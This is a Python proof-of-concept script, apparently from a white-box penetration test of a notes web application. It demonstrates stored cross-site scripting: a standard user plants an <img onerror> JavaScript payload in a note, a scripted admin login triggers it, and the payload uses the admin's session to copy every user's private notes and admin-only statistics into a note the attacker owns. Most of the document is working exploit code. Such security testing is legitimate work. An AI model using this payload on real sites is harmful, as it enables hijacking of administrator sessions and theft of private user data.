"""Breaker 1: Stored XSS in notes -> runs as the admin -> user1 steals every user's private notes.

Root cause (white-box): app.py loadNotes() (lines 104-111) builds the notes list with
    container.innerHTML = ... ${n.title} ... ${n.body} ...
with no HTML escaping, and there is no Content-Security-Policy header. The admin's /notes
view lists ALL users' notes, so a note written by a standard user executes in the admin's
browser with the admin's session. HttpOnly stops the script from reading the cookie, but it
does not stop the script from *using* the cookie via same-origin fetch().

Requires: pip install requests playwright && python -m playwright install chromium
"""
import os

from playwright.sync_api import sync_playwright

from common import BASE, CREDS, banner, check_target, login, show, step, verdict

HERE = os.path.dirname(os.path.abspath(__file__))
SHOT = os.path.join(HERE, "evidence", "test1_admin_browser_after_xss.png")

banner("BREAKER 1: Stored XSS -> admin session riding -> cross-user data theft")
check_target()

step(1, "Log in as user1 (standard user) and confirm user1 CANNOT read user2's note #2")
u1 = login("user1")
r = u1.get(f"{BASE}/notes/2")
show(r)
assert r.status_code == 403, "expected the normal IDOR check to block this"

step(2, "user1 creates an empty 'drop box' note that the payload will write stolen data into")
r = u1.post(f"{BASE}/notes", json={"title": "drop box", "body": "empty"})
show(r)
drop_id = r.json()["id"]

step(3, "user1 creates a note whose body contains an HTML/JS payload")
js = (
    "fetch('/notes').then(r=>r.json()).then(n=>"
    "fetch('/admin/stats').then(r=>r.json()).then(s=>"
    f"fetch('/notes/{drop_id}',{{method:'PUT',headers:{{'Content-Type':'application/json'}},"
    "body:JSON.stringify({title:'EXFIL',body:JSON.stringify({stats:s,notes:n.notes})})})))"
)
payload = f'<img src=x onerror="{js}">'
print(f"    payload = {payload}")
r = u1.post(f"{BASE}/notes", json={"title": "Meeting notes", "body": payload})
show(r)
assert payload in r.text.replace("\\\"", "\""), "server stored the payload unmodified"
print("    Server accepted and stored the payload verbatim (no input validation / encoding).")

step(4, "The admin logs in through a normal browser and opens the home page (headless Chromium)")
with sync_playwright() as p:
    browser = p.chromium.launch()
    page = browser.new_page()
    page.goto(BASE + "/")
    page.fill("#username", "admin")
    page.fill("#password", CREDS["admin"])
    page.click("text=Login")
    # refreshStatus() -> loadNotes() -> innerHTML -> <img onerror> fires in the admin's origin
    page.wait_for_timeout(2500)
    os.makedirs(os.path.dirname(SHOT), exist_ok=True)
    page.screenshot(path=SHOT, full_page=True)
    print(f"    Screenshot of the admin's page saved: {os.path.relpath(SHOT, HERE)}")
    browser.close()

step(5, f"user1 reads back their own drop box note #{drop_id}")
r = u1.get(f"{BASE}/notes/{drop_id}")
note = r.json()
print(f"    -> HTTP {r.status_code}  title={note['title']!r}")
print(f"    body = {note['body'][:600]}")

stolen = "Private note for user2" in note["body"]
has_stats = '"users"' in note["body"]
print(f"\n    Contains user2's private note text?  {stolen}")
print(f"    Contains admin-only /admin/stats data? {has_stats}")

verdict(
    stolen,
    "A standard user's note ran JavaScript in the admin's browser, read every user's private "
    "notes and admin-only stats, and wrote them into a note the attacker owns. This bypasses "
    "their R4 (ownership) and R5 (admin-only) controls without ever touching another sid."
    if stolen
    else "payload did not execute",
)
